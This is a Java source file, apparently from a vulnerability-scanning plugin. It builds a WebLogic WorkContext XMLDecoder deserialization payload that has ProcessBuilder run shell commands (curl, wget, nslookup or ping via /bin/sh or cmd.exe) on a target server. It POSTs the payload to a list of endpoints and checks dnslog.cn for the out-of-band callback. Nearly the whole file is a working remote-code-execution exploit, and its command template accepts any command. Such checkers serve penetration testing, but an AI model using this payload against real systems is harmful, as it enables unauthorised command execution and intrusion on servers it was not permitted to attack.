package com.artplugin;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class XmlVerify {
    public static String verify(String target, String callbackDomain, String pocName, String[] endpoints) throws Exception {
        String cookie = null;
        String domain = callbackDomain == null ? "" : callbackDomain.trim();
        boolean auto = false;
        if (domain.isEmpty()) {
            HttpURLConnection conn = (HttpURLConnection)new URL("http://www.dnslog.cn/getdomain.php").openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0");
            if (conn.getResponseCode() == 200) {
                String setCookie = conn.getHeaderField("Set-Cookie");
                if (setCookie != null && setCookie.contains("PHPSESSID=")) {
                    int i = setCookie.indexOf("PHPSESSID=");
                    int j = setCookie.indexOf(59, i);
                    cookie = setCookie.substring(i, j < 0 ? setCookie.length() : j);
                }
                domain = XmlVerify.readBody(conn.getInputStream()).trim();
                auto = true;
            }
        }
        if (domain.isEmpty()) {
            return "\u672a\u786e\u8ba4\uff1a\u65e0\u6cd5\u8fde\u63a5 dnslog.cn \u4e14\u672a\u586b\u5199\u56de\u8fde\u57df\u540d";
        }
        String token = "art" + Long.toHexString(System.nanoTime());
        String host = token + "." + domain;
        String oobUrl = "http://" + host + "/";
        String linuxCmd = "curl -s " + oobUrl + " >/dev/null 2>&1 || wget -q -O /dev/null " + oobUrl
                + " || nslookup " + host + " || ping -c 1 " + host;
        String winCmd = "nslookup " + host;
        String linuxXml = XmlVerify.buildXml(new String[]{"/bin/sh", "-c", linuxCmd});
        String winXml = XmlVerify.buildXml(new String[]{"cmd.exe", "/c", winCmd});
        String base = target.endsWith("/") ? target : target + "/";
        int sent = 0;
        int lastCode = -1;
        for (String endpoint : endpoints) {
            for (String payloadXml : new String[]{linuxXml, winXml}) {
                try {
                    lastCode = XmlVerify.postXml(base + endpoint, payloadXml);
                    ++sent;
                }
                catch (Exception e) {
                    System.out.println("[\u9012\u5f52\u63a2\u9488] " + endpoint + " \u53d1\u9001\u5931\u8d25\uff1a" + e);
                }
            }
        }
        if (sent == 0) {
            return "\u672a\u786e\u8ba4\uff1aXMLDecoder \u63a2\u9488\u53d1\u9001\u5931\u8d25\uff08HTTP " + lastCode + "\uff09";
        }
        if (auto) {
            for (int i = 0; i < 15; ++i) {
                Thread.sleep(1000L);
                String records = XmlVerify.dnslogRecords(cookie);
                if (records == null || !records.contains(token)) continue;
                return "\u5df2\u9a8c\u8bc1\uff1a\u76ee\u6807\u6267\u884c XMLDecoder \u56de\u8fde\u4efb\u52a1 " + host + "\uff0c\u5b58\u5728 " + pocName;
            }
            return "\u672a\u786e\u8ba4\uff1a\u5df2\u5411 " + sent + " \u4e2a\u8bf7\u6c42\u53d1\u9001 XMLDecoder OOB \u63a2\u9488\uff08HTTP " + lastCode + "\uff09\uff0c15 \u79d2\u5185 DNSLog \u672a\u6536\u5230\u8bb0\u5f55\uff08\u76ee\u6807\u4e0d\u51fa\u7f51\u3001\u547d\u4ee4\u4e0d\u53ef\u7528\u6216\u6f0f\u6d1e\u5df2\u4fee\u590d\uff09";
        }
        return "OOB\u5df2\u53d1\u9001\uff1a\u8bf7\u5230 DNSLog \u5e73\u53f0\u786e\u8ba4\u662f\u5426\u51fa\u73b0\u8bb0\u5f55 " + host + "\uff08HTTP " + lastCode + "\uff09";
    }

    private static String buildXml(String[] cmds) {
        StringBuilder sb = new StringBuilder();
        sb.append("<soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\">");
        sb.append("<soapenv:Header><work:WorkContext xmlns:work=\"http://bea.com/2004/06/soap/workarea/\"><java>");
        sb.append("<void class=\"java.lang.ProcessBuilder\"><array class=\"java.lang.String\" length=\"");
        sb.append(cmds.length).append("\">");
        for (int i = 0; i < cmds.length; ++i) {
            sb.append("<void index=\"").append(i).append("\"><string>");
            sb.append(XmlVerify.escapeXml(cmds[i]));
            sb.append("</string></void>");
        }
        sb.append("</array><void method=\"start\"/></void></java></work:WorkContext></soapenv:Header>");
        sb.append("<soapenv:Body/></soapenv:Envelope>");
        return sb.toString();
    }

    private static String escapeXml(String s) {
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    private static int postXml(String url, String xml) throws IOException {
        HttpURLConnection conn = (HttpURLConnection)new URL(url).openConnection();
        conn.setConnectTimeout(5000);
        conn.setReadTimeout(8000);
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "text/xml;charset=UTF-8");
        byte[] bytes = xml.getBytes("UTF-8");
        conn.setFixedLengthStreamingMode(bytes.length);
        OutputStream os = conn.getOutputStream();
        os.write(bytes);
        os.flush();
        os.close();
        int code = conn.getResponseCode();
        InputStream is = code >= 400 ? conn.getErrorStream() : conn.getInputStream();
        if (is != null) {
            XmlVerify.readBody(is);
        }
        conn.disconnect();
        return code;
    }

    private static String dnslogRecords(String cookie) {
        try {
            HttpURLConnection conn = (HttpURLConnection)new URL("http://www.dnslog.cn/getrecords.php").openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0");
            if (cookie != null) {
                conn.setRequestProperty("Cookie", cookie);
            }
            if (conn.getResponseCode() == 200) {
                return XmlVerify.readBody(conn.getInputStream());
            }
        }
        catch (Exception exception) {
            // empty catch block
        }
        return null;
    }

    private static String readBody(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[1024];
        int n;
        while ((n = in.read(buf)) != -1) {
            bos.write(buf, 0, n);
        }
        return new String(bos.toByteArray(), "UTF-8");
    }
}
